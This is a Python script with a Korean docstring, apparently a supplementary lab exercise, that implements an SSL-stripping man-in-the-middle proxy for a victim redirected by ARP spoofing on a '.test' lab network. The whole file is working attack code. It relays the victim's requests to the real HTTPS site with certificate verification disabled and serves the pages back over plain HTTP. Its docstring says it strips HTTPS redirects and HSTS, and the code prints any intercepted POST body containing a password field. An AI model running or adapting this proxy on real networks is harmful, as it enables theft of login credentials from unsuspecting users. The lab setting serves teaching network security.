#!/usr/bin/env python3
"""실습 4 추가: SSL 스트리핑 프록시 (mitm, 10.20.30.66).

2장의 ARP 스푸핑으로 피해자(pc)의 웹 트래픽이 이 노드로 오는 상황을 가정한다.
피해자가 http://secure.hanbit.test 로 평문 접속하면, 이 프록시가 대신 진짜
사이트에 HTTPS로 접속해 내용을 가져오고, 피해자에게는 계속 평문 HTTP로 돌려준다.
사이트가 보낸 301(HTTPS로 올려 보내기)과 HSTS 헤더는 떼어 낸다.
그래서 피해자의 브라우저 주소창은 http 인 채로 로그인 폼이 뜨고,
피해자가 보낸 비밀번호가 이 프록시에 평문으로 남는다.
"""
import http.server, ssl, urllib.request

UP = "https://secure.hanbit.test"           # 올려다볼 진짜 사이트
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE

class Strip(http.server.BaseHTTPRequestHandler):
    def _relay(self, body=None):
        req = urllib.request.Request(UP+self.path, data=body, method=self.command)
        req.add_header("Host","secure.hanbit.test")
        with urllib.request.urlopen(req, context=ctx) as r:
            page = r.read()
        self.send_response(200)
        self.send_header("Content-Type","text/html; charset=utf-8")  # HSTS·301은 떼어 낸다
        self.end_headers(); self.wfile.write(page)
    def do_GET(self): self._relay()
    def do_POST(self):
        n=int(self.headers.get("Content-Length",0)); body=self.rfile.read(n)
        if b"pw=" in body:
            print("[mitm] 가로챈 평문 로그인:", body.decode("utf-8","replace"), flush=True)
        self._relay(body)
    def log_message(self,*a): pass

http.server.HTTPServer(("0.0.0.0",80), Strip).serve_forever()
